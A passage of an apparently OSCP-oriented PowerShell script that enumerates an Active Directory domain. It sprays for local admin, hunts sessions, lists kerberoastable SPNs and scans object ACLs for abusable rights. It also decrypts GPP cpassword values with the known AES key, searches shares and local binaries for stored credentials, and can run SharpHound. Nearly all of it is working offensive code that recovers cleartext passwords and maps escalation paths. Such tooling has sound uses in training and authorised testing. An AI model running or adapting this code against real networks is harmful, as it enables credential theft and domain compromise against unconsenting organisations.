        try { $hit = Test-LocalAdminViaSCM -ComputerName $c.HostName } catch {}
        if ($hit) {
            Write-Good "  LOCAL ADMIN -> $($c.HostName)"
            $adminBoxes += $c.HostName
            Write-Finding 'CRIT' "Current user has local admin on $($c.HostName)"
        } else {
            Write-Fail "  no access  -> $($c.HostName)"
        }
    }
    Save-Section '05_local_admin_access.txt' ($adminBoxes -join "`r`n")
    $Script:Summary.AdminBoxes = $adminBoxes
} else {
    Write-Banner "5. LOCAL ADMIN SPRAY  [SKIPPED]"
}

# ============================================================================
# 6. SESSION HUNTING (NetSessionEnum + PsLoggedOn fallback)  -- 22.3.2
# ============================================================================
Write-Banner "6. SESSION HUNTING"

# 6.0 -- Registry ACL diagnostic (book pg.730: explains why NetSessionEnum often fails)
Write-Step "Checking local SrvsvcSessionInfo registry ACL (NetSessionEnum permission model)..."
try {
    $regAcl = Get-Acl 'HKLM:SYSTEM\CurrentControlSet\Services\LanmanServer\DefaultSecurity\' -ErrorAction Stop
    $regOut = "Path:  $($regAcl.Path)`r`nOwner: $($regAcl.Owner)`r`nGroup: $($regAcl.Group)`r`nAccess:`r`n"
    foreach ($a in $regAcl.Access) {
        $regOut += ("  {0,-50} {1,-12} {2}`r`n" -f $a.IdentityReference, $a.AccessControlType, $a.RegistryRights)
    }
    Save-Section '06_registry_acl_lanmanserver.txt' $regOut
    if ($regAcl.Access | Where-Object { $_.IdentityReference -like '*Authenticated Users*' -and $_.AccessControlType -eq 'Allow' }) {
        Write-Good "  Authenticated Users CAN read SrvsvcSessionInfo - NetSessionEnum likely works"
    } else {
        Write-Info "  Authenticated Users cannot read - NetSessionEnum will likely return Access Denied on this box"
        Write-Info "  (Default since Win10 1709 / Server 2019 1809 - see book pg.731)"
    }
} catch { Write-Fail "  Could not read registry ACL: $_" }

# 6a -- NetSessionEnum via P/Invoke
$netSessionType = @'
using System;
using System.Runtime.InteropServices;
public class NetSession {
    [StructLayout(LayoutKind.Sequential)]
    public struct SESSION_INFO_10 {
        [MarshalAs(UnmanagedType.LPWStr)] public string sesi10_cname;
        [MarshalAs(UnmanagedType.LPWStr)] public string sesi10_username;
        public uint sesi10_time;
        public uint sesi10_idle_time;
    }
    [DllImport("Netapi32.dll", SetLastError=true)]
    public static extern int NetSessionEnum(
        [In, MarshalAs(UnmanagedType.LPWStr)] string ServerName,
        [In, MarshalAs(UnmanagedType.LPWStr)] string UncClientName,
        [In, MarshalAs(UnmanagedType.LPWStr)] string UserName,
        int Level, out IntPtr bufptr, int prefmaxlen,
        ref int entriesread, ref int totalentries, ref int resume_handle);
    [DllImport("Netapi32.dll")]
    public static extern int NetApiBufferFree(IntPtr Buffer);
}
'@
if (-not ('NetSession' -as [type])) { Add-Type -TypeDefinition $netSessionType }

function Get-NetSessionRemote {
    param([string]$ComputerName)
    $buf=[IntPtr]::Zero; $er=0; $tr=0; $rh=0
    $r = [NetSession]::NetSessionEnum($ComputerName,$null,$null,10,[ref]$buf,-1,[ref]$er,[ref]$tr,[ref]$rh)
    if ($r -ne 0) { return @{ Error = "NetSessionEnum rc=$r (ACCESS_DENIED=5)" } }
    $structSize=[Runtime.InteropServices.Marshal]::SizeOf([type]([NetSession+SESSION_INFO_10]))
    $sessions = @()
    for ($i=0;$i -lt $er;$i++) {
        $cur = [IntPtr]([Int64]$buf + ($i * $structSize))
        $s   = [Runtime.InteropServices.Marshal]::PtrToStructure($cur, [type]([NetSession+SESSION_INFO_10]))
        $sessions += [pscustomobject]@{
            Server   = $ComputerName
            Client   = $s.sesi10_cname
            User     = $s.sesi10_username
            ActiveSec= $s.sesi10_time
            IdleSec  = $s.sesi10_idle_time
        }
    }
    [NetSession]::NetApiBufferFree($buf) | Out-Null
    return @{ Sessions = $sessions }
}

$allSessions = @()
foreach ($c in $computers) {
    if (-not $c.HostName) { continue }
    Write-Step "  $($c.HostName) ..."
    $r = Get-NetSessionRemote -ComputerName $c.HostName
    if ($r.Error) {
        Write-Fail "    $($r.Error)"
    } elseif ($r.Sessions.Count -eq 0) {
        Write-Info "    no sessions"
    } else {
        foreach ($s in $r.Sessions) {
            Write-Good "    session: user=$($s.User)  client=$($s.Client)"
            $allSessions += $s
            if ($s.User -and $s.User -notmatch '^\s*$') {
                $isPriv = $privUsers | Where-Object { $_.Username -eq $s.User }
                if ($isPriv) { Write-Finding 'CRIT' "Privileged user $($s.User) has session on $($c.HostName)" }
            }
        }
    }
}
Save-Section '06_sessions_netsessionenum.csv' ($allSessions | ConvertTo-Csv -NoTypeInformation)

# 6b -- PsLoggedOn fallback (if available)
if ($PsLoggedOnPath) {
    Write-Step "Running PsLoggedOn against all hosts (Remote Registry dependent)..."
    $psLoggedOut = New-Object System.Text.StringBuilder
    foreach ($c in $computers) {
        if (-not $c.HostName) { continue }
        [void]$psLoggedOut.AppendLine("==== $($c.HostName) ====")
        $out = & $PsLoggedOnPath -accepteula -nobanner "\\$($c.HostName)" 2>&1 | Out-String
        [void]$psLoggedOut.AppendLine($out)
        if ($out -match 'CORP\\(\S+)|\\\\([^\\]+)\\') {
            Write-Good "  $($c.HostName): $((($out -split "`r?`n") | Where-Object { $_ -match '\\\\' }) -join '; ')"
        }
        # Flag privileged users
        foreach ($p in $privUsers) {
            if ($out -match "\\$($p.Username)\b") {
                Write-Finding 'CRIT' "PsLoggedOn: $($p.Username) is logged on $($c.HostName)"
            }
        }
    }
    Save-Section '06_sessions_psloggedon.txt' $psLoggedOut.ToString()
}

# ============================================================================
# 7. SPN ENUMERATION  -- 22.3.3
# ============================================================================
Write-Banner "7. SERVICE PRINCIPAL NAMES (SPNs)"
$spnUsers = $users | Where-Object { $_.SPN }
Write-Good "User accounts with SPN(s) (kerberoastable): $($spnUsers.Count)"
foreach ($s in $spnUsers) {
    Write-Good "  $($s.Username) -> $($s.SPN)"
    if ($s.Username -ne 'krbtgt') {
        Write-Finding 'HIGH' "Kerberoastable: $($s.Username)  SPN=$($s.SPN)"
    }
}
Save-Section '07_spns_user.txt' ($spnUsers | Format-List Username,SPN,MemberOf | Out-String)

# Computer SPNs (informational)
$compSpn = $computers | Where-Object { $_.SPNs } | Select-Object HostName,SPNs
Save-Section '07_spns_computer.txt' ($compSpn | Format-List | Out-String)

# Also fire native setspn
$setspnOut = & setspn.exe -T $Script:Domain.Name -Q '*/*' 2>&1 | Out-String
Save-Section '07_spns_setspn.txt' $setspnOut

# Resolve hostnames referenced in SPNs (book pg.734 does nslookup on web04.corp.com)
Write-Step "Resolving hostnames referenced by SPNs..."
$spnHosts = @()
foreach ($s in $spnUsers) {
    foreach ($spn in ($s.SPN -split '; ')) {
        if ($spn -match '/([^:/]+)') { $spnHosts += $Matches[1] }
    }
}
$spnHosts = $spnHosts | Sort-Object -Unique | Where-Object { $_ -ne 'changepw' -and $_ }
$nslookupOut = New-Object System.Text.StringBuilder
foreach ($h in $spnHosts) {
    try {
        $ips = [System.Net.Dns]::GetHostAddresses($h) | Where-Object AddressFamily -eq 'InterNetwork' | ForEach-Object IPAddressToString
        if ($ips) {
            Write-Good "  $h -> $($ips -join ', ')"
            [void]$nslookupOut.AppendLine("$h -> $($ips -join ', ')")
        } else {
            Write-Info "  $h -> (no A record)"
            [void]$nslookupOut.AppendLine("$h -> (no A record)")
        }
    } catch {
        Write-Fail "  $h -> resolution failed"
        [void]$nslookupOut.AppendLine("$h -> resolution failed")
    }
}
Save-Section '07_spns_resolved.txt' $nslookupOut.ToString()

# ============================================================================
# 8. OBJECT PERMISSIONS / ACLs  -- 22.3.4  (most critical section)
# ============================================================================
Write-Banner "8. OBJECT PERMISSIONS / ACLs"

# Build the list of identities to check: current user SID + all groups they're in
$myIdentities = @($env:USERDOMAIN + '\' + $env:USERNAME)
$myIdentitiesSid = @($me.SID)
foreach ($g in $myGroups) {
    $myIdentities    += "$env:USERDOMAIN\$($g.Name)"
    $myIdentitiesSid += $g.SID
}
# Also include well-known ones the user always belongs to
$myIdentities += @('Everyone','Authenticated Users','Domain Users','BUILTIN\Users','NT AUTHORITY\Authenticated Users')

Write-Step "Identities to check against ACLs:"
$myIdentities | ForEach-Object { Write-Info "  $_" }

# Permissions we care about (book pg. 736)
$interestingRights = 'GenericAll|GenericWrite|WriteOwner|WriteDacl|AllExtendedRights|ForceChangePassword|Self|WriteProperty'

# Expected-by-design identities - having rights via these is normal AD behavior.
# We log them quietly but don't raise them as CRIT findings (would flood the report).
$expectedHighPriv = @(
    'BUILTIN\Administrators', 'NT AUTHORITY\SYSTEM', 'NT AUTHORITY\SELF',
    'NT AUTHORITY\NETWORK SERVICE', 'NT AUTHORITY\LOCAL SERVICE',
    'CREATOR OWNER', 'NT AUTHORITY\ENTERPRISE DOMAIN CONTROLLERS',
    "$env:USERDOMAIN\Domain Admins", "$env:USERDOMAIN\Enterprise Admins",
    "$env:USERDOMAIN\Schema Admins", "$env:USERDOMAIN\Domain Controllers",
    "$env:USERDOMAIN\Key Admins", "$env:USERDOMAIN\Enterprise Key Admins",
    "$env:USERDOMAIN\Read-only Domain Controllers",
    "$env:USERDOMAIN\Enterprise Read-only Domain Controllers"
)
# Determine if the *current user* is in one of these expected high-priv groups.
# If so, hits via that identity are unsurprising and should be info-only.
$weAreHighPriv = $myGroups | Where-Object {
    $expectedHighPriv -contains "$env:USERDOMAIN\$($_.Name)"
}

Write-Step "Scanning ACLs of every domain object for grants to current user / their groups..."
Write-Info "  (Identities considered 'expected by design': $($expectedHighPriv.Count) principals)"
if ($weAreHighPriv) {
    Write-Info "  Current user is already in: $($weAreHighPriv.Name -join ', ') -- ACL hits will be info-only"
}
$aclHits = New-Object System.Collections.ArrayList
$allObjResults = Invoke-LDAPSearch -Filter '(|(objectCategory=user)(objectCategory=group)(objectCategory=computer))' `
                                    -Properties @('distinguishedname','samaccountname','objectclass')
foreach ($r in $allObjResults) {
    $dn = $r.Properties['distinguishedname'][0]
    $sam = $r.Properties['samaccountname'][0]
    try {
        $entry = [adsi]"LDAP://$pdc/$dn"
        $acl   = $entry.psbase.ObjectSecurity.Access
    } catch { continue }
    foreach ($ace in $acl) {
        $id = $ace.IdentityReference.Value
        $matched = $myIdentities | Where-Object { $id -eq $_ -or $id -like "*\$($_ -replace '.*\\','')" }
        if (-not $matched) { continue }
        if ($ace.ActiveDirectoryRights -match $interestingRights -and $ace.AccessControlType -eq 'Allow') {
            $isExpected = $expectedHighPriv -contains $id
            $hit = [pscustomobject]@{
                TargetDN    = $dn
                TargetName  = $sam
                Identity    = $id
                Rights      = $ace.ActiveDirectoryRights
                Inherited   = $ace.IsInherited
                Expected    = $isExpected
            }
            [void]$aclHits.Add($hit)
            if (-not $isExpected) {
                # This is the interesting case: a non-default principal has powerful rights
                Write-Finding 'CRIT' "$id has $($ace.ActiveDirectoryRights) on $sam ($dn)"
            }
        }
    }
}
$unexpectedHits = $aclHits | Where-Object { -not $_.Expected }
Write-Good "ACL hits: $($aclHits.Count) total, $($unexpectedHits.Count) unexpected (suspicious)"
Save-Section '08_acl_hits_current_user.csv' ($aclHits | ConvertTo-Csv -NoTypeInformation)
Save-Section '08_acl_hits_unexpected.csv'   ($unexpectedHits | ConvertTo-Csv -NoTypeInformation)

# Also dump ACLs of high-value groups for reference (who can mess with Domain Admins?)
Write-Step "Dumping ACLs of high-value groups (who has GenericAll/Write* on them?)..."
$hvACLs = New-Object System.Text.StringBuilder
foreach ($hv in @('Domain Admins','Enterprise Admins','Administrators','Schema Admins')) {
    $g = $groups | Where-Object { $_.Name -eq $hv } | Select-Object -First 1
    if (-not $g) { continue }
    [void]$hvACLs.AppendLine("==== $hv ($($g.DN)) ====")
    try {
        $entry = [adsi]"LDAP://$pdc/$($g.DN)"
        foreach ($ace in $entry.psbase.ObjectSecurity.Access) {
            if ($ace.ActiveDirectoryRights -match $interestingRights -and $ace.AccessControlType -eq 'Allow') {
                [void]$hvACLs.AppendLine(("  {0,-45} {1}" -f $ace.IdentityReference.Value, $ace.ActiveDirectoryRights))
            }
        }
    } catch {}
}
Save-Section '08_acl_high_value_groups.txt' $hvACLs.ToString()

# ============================================================================
# 9. DOMAIN SHARES + SYSVOL + GPP cpassword  -- 22.3.5
# ============================================================================
Write-Banner "9. DOMAIN SHARES + SYSVOL HUNT"

# NetShareEnum P/Invoke - the reliable share-enumeration API (same one PowerView uses).
# Works without the Computer Browser service (which net.exe view depends on and is
# disabled on modern Windows). No locale dependency, handles share names with spaces.
$netShareType = @'
using System;
using System.Runtime.InteropServices;
public class NetShare {
    [StructLayout(LayoutKind.Sequential)]
    public struct SHARE_INFO_1 {
        [MarshalAs(UnmanagedType.LPWStr)] public string shi1_netname;
        public uint shi1_type;
        [MarshalAs(UnmanagedType.LPWStr)] public string shi1_remark;
    }
    [DllImport("Netapi32.dll", CharSet=CharSet.Unicode, SetLastError=true)]
    public static extern int NetShareEnum(
        [MarshalAs(UnmanagedType.LPWStr)] string ServerName,
        int Level, out IntPtr bufptr, int prefmaxlen,
        ref int entriesread, ref int totalentries, ref int resume_handle);
    [DllImport("Netapi32.dll")]
    public static extern int NetApiBufferFree(IntPtr Buffer);
}
'@
if (-not ('NetShare' -as [type])) { Add-Type -TypeDefinition $netShareType }

function Get-NetShareList {
    <# Returns array of [pscustomobject]{Name, Type, Remark} for a host, or $null on failure.
       Type values:
         0           STYPE_DISKTREE  (file share)
         1           STYPE_PRINTQ
         2           STYPE_DEVICE
         3           STYPE_IPC
         0x80000000  STYPE_SPECIAL   (hidden / admin)  bit-or with the above
       Disk shares: (Type -band 0x7FFFFFFF) -eq 0
    #>
    param([Parameter(Mandatory)][string]$Server)
    $buf = [IntPtr]::Zero
    $er = 0; $tr = 0; $rh = 0
    $rc = [NetShare]::NetShareEnum($Server, 1, [ref]$buf, -1, [ref]$er, [ref]$tr, [ref]$rh)
    if ($rc -ne 0 -and $rc -ne 234) {  # 234 = ERROR_MORE_DATA (still has data)
        return @{ Error = "NetShareEnum rc=$rc" }
    }
    $size = [Runtime.InteropServices.Marshal]::SizeOf([type]([NetShare+SHARE_INFO_1]))
    $shares = @()
    for ($i = 0; $i -lt $er; $i++) {
        $cur = [IntPtr]([Int64]$buf + ($i * $size))
        $obj = [Runtime.InteropServices.Marshal]::PtrToStructure($cur, [type]([NetShare+SHARE_INFO_1]))
        $shares += [pscustomobject]@{
            Name   = $obj.shi1_netname
            Type   = $obj.shi1_type
            Remark = $obj.shi1_remark
            IsDisk = (($obj.shi1_type -band 0x7FFFFFFF) -eq 0)
            IsAdmin= (($obj.shi1_type -band 0x80000000) -ne 0)
        }
    }
    [NetShare]::NetApiBufferFree($buf) | Out-Null
    return @{ Shares = $shares }
}

# Build the host list. Use dnshostname when available, fall back to samAccountName
# (strip the trailing $), and also try the IP if dns lookup fails.
$enumHosts = New-Object System.Collections.ArrayList
foreach ($c in $computers) {
    $names = @()
    if ($c.HostName) { $names += $c.HostName }
    if ($c.SAM)      { $names += $c.SAM.TrimEnd('$') }
    $names = @($names | Where-Object { $_ } | Sort-Object -Unique)
    foreach ($n in $names) {
        [void]$enumHosts.Add([pscustomobject]@{ Name = $n; SourceDN = $c.DN })
        break  # only the first usable name per AD object
    }
}
# Also enumerate any extra hosts the operator gave us (workgroup boxes, NAS, etc.)
foreach ($extra in ($ExtraHosts -split '[,\s]+' | Where-Object { $_ })) {
    [void]$enumHosts.Add([pscustomobject]@{ Name = $extra.Trim(); SourceDN = '<user-provided>' })
}
# Also try every IP we observed in sessions (these are clients with active connections - they may have shares)
foreach ($s in $allSessions) {
    if ($s.Client -and $s.Client -match '\\\\(\[[0-9a-f:]+\]|\d+\.\d+\.\d+\.\d+|[\w.-]+)') {
        $ip = $Matches[1]
        if (-not ($enumHosts.Name -contains $ip)) {
            [void]$enumHosts.Add([pscustomobject]@{ Name = $ip; SourceDN = '<from-session>' })
        }
    }
}
Write-Info "Enumerating shares on $($enumHosts.Count) hosts (NetShareEnum API + net view fallback)"
if ($ExtraHosts.Count) {
    Write-Info "  Including extra (non-AD) hosts: $($ExtraHosts -join ', ')"
}

$shareList = New-Object System.Collections.ArrayList
$missCount = 0

foreach ($eh in $enumHosts) {
    $hostname = $eh.Name
    Write-Step "  $hostname"

    # Primary: NetShareEnum P/Invoke - reliable, no locale, no browser-service dep
    $foundViaApi = $false
    $shares = @()
    try {
        $r = Get-NetShareList -Server $hostname
        if ($r -and $r.Shares) {
            $shares = $r.Shares
            $foundViaApi = $true
            Write-Info "    found $($shares.Count) share(s) via NetShareEnum"
        } elseif ($r -and $r.Error) {
            Write-Fail "    NetShareEnum: $($r.Error)"
        }
    } catch {
        Write-Fail "    NetShareEnum threw: $_"
    }

    # Fallback: net view (which itself often fails on modern Windows)
    if (-not $foundViaApi) {
        $netView = & net.exe view "\\$hostname" /all 2>&1 | Out-String
        if ($netView -notmatch 'System error') {
            # Locale-independent parse: net view tables have lines like:
            #   <shareName> <whitespace 2+> <typeWord> <whitespace 2+> <remark>
            # We can't rely on the typeWord being "Disk" (localized) so we look for
            # the structural pattern. Then filter: anything that's clearly a printer
            # (ends in "$" suffix matching print queues is handled separately).
            $inTable = $false
            foreach ($line in ($netView -split "`r?`n")) {
                if ($line -match '^-{5,}') { $inTable = $true; continue }
                if (-not $inTable) { continue }
                if ($line -match '^The command completed' -or $line.Trim() -eq '') { continue }
                # Two-or-more-space columns
                $cols = $line -split '\s{2,}'
                if ($cols.Count -ge 2) {
                    $name = $cols[0].Trim()
                    if ($name -and $name -notmatch '^Share name|^Shared resources') {
                        # Default to disk; net view fallback won't reliably tell us the type
                        $shares += [pscustomobject]@{
                            Name   = $name
                            IsDisk = $true
                            IsAdmin= ($name -like '*$')
                            Remark = if ($cols.Count -ge 3) { $cols[2].Trim() } else { '' }
                        }
                    }
                }
            }
            if ($shares.Count -gt 0) {
                Write-Info "    found $($shares.Count) share(s) via net view"
            } else {
                Write-Fail "    no shares parseable from net view output"
                $missCount++
                continue
            }
        } else {
            Write-Fail "    cannot reach $hostname"
            $missCount++
            continue
        }
    }

    # For each share: test readability + record
    foreach ($sh in $shares) {
        if (-not $sh.IsDisk) { continue }  # skip print queues, IPC
        $unc = "\\$hostname\$($sh.Name)"
        $accessible = $false
        $listed = $null
        try {
            # Test-Path with -ErrorAction is more reliable than [Directory]::Exists
            # which has internal caching and silent failure modes
            $accessible = Test-Path -LiteralPath $unc -ErrorAction SilentlyContinue
            if ($accessible) {
                # Try to actually list it - sometimes Test-Path returns true but read fails
                $listed = Get-ChildItem -LiteralPath $unc -Force -ErrorAction SilentlyContinue | Select-Object -First 1
            }
        } catch { $accessible = $false }
        $entry = [pscustomobject]@{
            Host     = $hostname
            Share    = $sh.Name
            UNC      = $unc
            Readable = $accessible
            IsAdmin  = $sh.IsAdmin
            Remark   = $sh.Remark
        }
        [void]$shareList.Add($entry)
        if ($accessible) {
            $tag = if ($sh.IsAdmin) { '[READABLE, admin]' } else { '[READABLE]' }
            Write-Good "    $unc  $tag"
            if ($sh.Name -notin @('ADMIN$','C$','IPC$','NETLOGON','SYSVOL','print$')) {
                Write-Finding 'MED' "Non-default readable share: $unc"
            }
        } else {
            Write-Info "    $unc  [denied]"
        }
    }
}
if ($missCount -gt 0) {
    Write-Info "  $missCount host(s) could not be enumerated (offline, blocked, or no shares)"
}
Save-Section '09_shares.csv' ($shareList | ConvertTo-Csv -NoTypeInformation)

# GPP cpassword decryption
function Convert-GPPCpassword {
    param([string]$cpassword)
    try {
        $mod = $cpassword.Length % 4
        switch ($mod) {
            1 { $cpassword = $cpassword.Substring(0, $cpassword.Length - 1) }
            2 { $cpassword += '==' }
            3 { $cpassword += '=' }
        }
        $base64 = [Convert]::FromBase64String($cpassword)
        $key = [byte[]](0x4e,0x99,0x06,0xe8,0xfc,0xb6,0x6c,0xc9,0xfa,0xf4,0x93,0x10,0x62,0x0f,0xfe,0xe8,
                       0xf4,0x96,0xe8,0x06,0xcc,0x05,0x79,0x90,0x20,0x9b,0x09,0xa4,0x33,0xb6,0x6c,0x1b)
        $aes = New-Object System.Security.Cryptography.AesManaged
        $aes.Mode = 'CBC'; $aes.Padding = 'PKCS7'
        $aes.Key  = $key
        $aes.IV   = New-Object byte[] 16
        $dec = $aes.CreateDecryptor()
        $out = $dec.TransformFinalBlock($base64, 0, $base64.Length)
        [System.Text.Encoding]::Unicode.GetString($out)
    } catch { "<decrypt-failed: $_>" }
}

Write-Step "Hunting SYSVOL for cpassword + sensitive files..."
$sysvol = "\\$($Script:Domain.Name)\SYSVOL\$($Script:Domain.Name)"
$gppFindings = New-Object System.Collections.ArrayList
if (Test-Path $sysvol) {
    Write-Good "SYSVOL readable at $sysvol"
    $xmls = Get-ChildItem -Path $sysvol -Recurse -Include 'Groups.xml','Services.xml','Scheduledtasks.xml','DataSources.xml','Printers.xml','Drives.xml' -ErrorAction SilentlyContinue
    foreach ($x in $xmls) {
        $content = Get-Content $x.FullName -Raw
        if ($content -match 'cpassword="([^"]+)"') {
            $cpw = $Matches[1]
            $plain = Convert-GPPCpassword $cpw
            $userName = if ($content -match 'userName="([^"]+)"') { $Matches[1] } else { '?' }
            Write-Finding 'CRIT' "GPP cpassword in $($x.FullName) decrypts to: $plain"
            [void]$gppFindings.Add([pscustomobject]@{
                File = $x.FullName; UserName = $userName; Cpassword = $cpw; Plaintext = $plain
            })
        }
    }
    $interesting = Get-ChildItem -Path $sysvol -Recurse -Include '*.bat','*.ps1','*.vbs','*.config','*.ini','*.xml' -ErrorAction SilentlyContinue
    Save-Section '09_sysvol_interesting_files.txt' ($interesting | Select-Object FullName,Length,LastWriteTime | Format-Table -AutoSize | Out-String)
} else {
    Write-Fail "SYSVOL not reachable - unusual"
}
Save-Section '09_gpp_cpasswords.txt' ($gppFindings | Format-List | Out-String)

# Hunt readable non-default shares for interesting files
Write-Step "Quick recursive scan of readable non-default shares for keywords..."
$keywords = 'password|passwd|secret|cred|connectionstring|api[-_ ]key|token'
$kwFindings = New-Object System.Collections.ArrayList
foreach ($s in $shareList | Where-Object { $_.Readable -and $_.Share -notin @('ADMIN$','C$','IPC$','NETLOGON','SYSVOL','print$') }) {
    try {
        $files = Get-ChildItem -Path $s.UNC -Recurse -File -ErrorAction SilentlyContinue | Where-Object { $_.Length -lt 1MB -and $_.Extension -match '\.(txt|xml|ini|conf|config|ps1|bat|vbs|yml|yaml|json|md|log)$' }
        foreach ($f in $files) {
            $c = Get-Content $f.FullName -Raw -ErrorAction SilentlyContinue
            if ($c -match $keywords) {
                $matchedLines = ($c -split "`r?`n") | Where-Object { $_ -match $keywords } | Select-Object -First 3
                [void]$kwFindings.Add([pscustomobject]@{
                    File = $f.FullName
                    Snippets = ($matchedLines -join " | ")
                })
                Write-Finding 'HIGH' "Keyword match in $($f.FullName)"
            }
        }
    } catch {}
}
Save-Section '09_share_keyword_hits.txt' ($kwFindings | Format-List | Out-String)

# --- NEW: embedded credentials in .exe/.dll on readable shares -- a real, recurring OSCP finding
# (custom admin tool / internal deploy script compiled to .exe with a hardcoded credential) that the
# text-extension-only scan above structurally cannot see. Get-Content -Raw is unreliable on binary
# content (null bytes break the line-split used for snippet extraction) -- use Select-String instead,
# which handles binary ASCII-substring matching correctly (verified).
Write-Step "Scanning binaries (.exe/.dll) on readable shares for embedded credentials..."
$exeKwFindings = New-Object System.Collections.ArrayList
foreach ($s in $shareList | Where-Object { $_.Readable -and $_.Share -notin @('ADMIN$','C$','IPC$','NETLOGON','SYSVOL','print$') }) {
    try {
        $bins = Get-ChildItem -Path $s.UNC -Recurse -File -Include *.exe,*.dll -ErrorAction SilentlyContinue | Where-Object { $_.Length -lt 50MB }
        foreach ($b in ($bins | Select-Object -First 50)) {
            $m = Select-String -Path $b.FullName -Pattern 'password\s*[:=]|passwd\s*[:=]|api[_-]?key\s*[:=]' -Encoding Default -ErrorAction SilentlyContinue | Select-Object -First 1
            if ($m) {
                $snippet = $m.Line.Trim(); if ($snippet.Length -gt 120) { $snippet = $snippet.Substring(0,120) }
                [void]$exeKwFindings.Add([pscustomobject]@{ File = $b.FullName; Snippet = $snippet })
                Write-Finding 'HIGH' "Possible hardcoded credential in binary: $($b.FullName)"
            }
        }
    } catch {}
}
Save-Section '09_share_binary_credential_hits.txt' ($exeKwFindings | Format-List | Out-String)

# --- NEW: same scan, but LOCAL to this host -- non-Microsoft installed apps' binaries. The share scan
# above only sees what's exposed over SMB; a lot of these custom tools live only on the box you're
# already sitting on. Reuses the win-privesc.ps1 approach.
Write-Step "Scanning THIS host's non-Microsoft installed apps for embedded credentials..."
$localBinFindings = New-Object System.Collections.ArrayList
$localNonMsDirs = @()
foreach ($rk in "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*","HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*") {
    Get-ItemProperty $rk 2>$null | Where-Object { $_.DisplayName -and $_.Publisher -notmatch 'Microsoft' -and $_.InstallLocation } |
        ForEach-Object { $localNonMsDirs += $_.InstallLocation }
}
$localBinHits = 0
foreach ($d in ($localNonMsDirs | Select-Object -Unique)) {
    if ($localBinHits -ge 5) { break }
    if (-not (Test-Path $d)) { continue }
    $bins = Get-ChildItem -Path $d -Recurse -File -Include *.exe,*.dll -ErrorAction SilentlyContinue | Where-Object { $_.Length -lt 50MB }
    foreach ($b in $bins) {
        if ($localBinHits -ge 5) { break }
        $m = Select-String -Path $b.FullName -Pattern 'password\s*[:=]|passwd\s*[:=]|api[_-]?key\s*[:=]' -Encoding Default -ErrorAction SilentlyContinue | Select-Object -First 1
        if ($m) {
            $localBinHits++
            $snippet = $m.Line.Trim(); if ($snippet.Length -gt 120) { $snippet = $snippet.Substring(0,120) }
            [void]$localBinFindings.Add([pscustomobject]@{ File = $b.FullName; Snippet = $snippet })
            Write-Finding 'HIGH' "Possible hardcoded credential in local binary: $($b.FullName)"
        }
    }
}
Save-Section '09_local_binary_credential_hits.txt' ($localBinFindings | Format-List | Out-String)

# ============================================================================
# 10. SHARPHOUND (optional)
# ============================================================================
if ($SharpHoundPath -and -not $SkipSharpHound) {
    Write-Banner "10. SHARPHOUND COLLECTION"
    Write-Step "Importing $SharpHoundPath ..."
    try {
        Import-Module $SharpHoundPath -DisableNameChecking
        $shOut = Join-Path $OutputPath 'sharphound'
        $null = New-Item -ItemType Directory -Force -Path $shOut
        Write-Step "Running Invoke-BloodHound -CollectionMethod All -OutputDirectory $shOut"
        Invoke-BloodHound -CollectionMethod All -OutputDirectory $shOut -OutputPrefix 'adenum' -RandomFilenames:$false
        Write-Good "SharpHound finished. Zip(s) in $shOut"
        Write-Info "Transfer the .zip to your Kali box and import into BloodHound (sudo neo4j start; bloodhound)"
    } catch {
        Write-Fail "SharpHound failed: $_"
    }
} else {
    Write-Banner "10. SHARPHOUND COLLECTION  [SKIPPED]"
}

# ============================================================================
# 11. HTML SUMMARY
# ============================================================================
Write-Banner "11. SUMMARY"
$sevColor = @{ 'CRIT'='Red'; 'HIGH'='Magenta'; 'MED'='Yellow' }
$Findings | Group-Object Severity | Sort-Object Name | ForEach-Object {
    $col = $sevColor[$_.Name]; if (-not $col) { $col = 'White' }
    Write-Host ("  {0,-6}  {1}" -f $_.Name, $_.Count) -ForegroundColor $col
}

# ----------------------------------------------------------------------------
# HTML REPORT - book-aligned narrative layout
# ----------------------------------------------------------------------------
Add-Type -AssemblyName System.Web
function HtmlEnc { param($s) [System.Web.HttpUtility]::HtmlEncode([string]$s) }
function Get-CnNames {
    param([string]$DNList)
    if (-not $DNList) { return '' }
    ($DNList -split '; ' | ForEach-Object {
        if ($_ -match '^CN=([^,]+),') { $Matches[1] } else { $_ }
    }) -join ', '
}

# Pre-compute clean data for the report
$kerberoastable = @($spnUsers | Where-Object { $_.Username -ne 'krbtgt' })
$asrepRoastable = @($users | Where-Object { $_.UAC_Raw -band $UAC_FLAGS['DONT_REQ_PREAUTH'] })
$unconstrainedComp = @()
$unconstrainedUser = @()
foreach ($u in $users) {
    if ($u.UAC_Raw -band $UAC_FLAGS['TRUSTED_FOR_DELEGATION']) { $unconstrainedUser += $u }
}
foreach ($c in $computers) {
    $ce = $compResults | Where-Object { $_.Properties['distinguishedname'][0] -eq $c.DN } | Select-Object -First 1
    if ($ce) {
        $uac = [Int64]$ce.Properties['useraccountcontrol'][0]
        if (($uac -band $UAC_FLAGS['TRUSTED_FOR_DELEGATION']) -and -not $c.IsDomainController) {
            $unconstrainedComp += $c
        }
    }
}
$passNotReqd = @($users | Where-Object { ($_.UAC_Raw -band $UAC_FLAGS['PASSWD_NOTREQD']) -and $_.Enabled })
$adminBoxes  = @($Script:Summary.AdminBoxes)
$privSessions = @($allSessions | Where-Object { $privUsers | Where-Object { $_.Username -eq $_.User } })

# Headline: the single highest-impact finding
$headline = $null; $headlineSev = 'INFO'
if ($me -and $me.MemberOf -match 'Domain Admins|Enterprise Admins|Schema Admins') {
    $headline = "You are already a member of a top-level privileged group - game over."
    $headlineSev = 'CRIT'
} elseif ($adminBoxes | Where-Object { $dcs.HostName -contains $_ }) {
    $headline = "You have local administrator on a DOMAIN CONTROLLER: $(($adminBoxes | Where-Object { $dcs.HostName -contains $_ }) -join ', ')"
    $headlineSev = 'CRIT'
} elseif ($adminBoxes.Count -gt 0) {
    $headline = "You have local administrator on $($adminBoxes.Count) machine(s): $($adminBoxes -join ', ')"
    $headlineSev = 'CRIT'
} elseif ($gppFindings.Count -gt 0) {
    $headline = "Cleartext password recovered from GPP cpassword in SYSVOL: $($gppFindings[0].Plaintext)"
    $headlineSev = 'CRIT'
} elseif ($unexpectedHits.Count -gt 0) {
    $top = $unexpectedHits[0]
    $headline = "You hold $($top.Rights) on '$($top.TargetName)' - review for privilege escalation."
    $headlineSev = 'CRIT'
} elseif ($kerberoastable.Count -gt 0) {
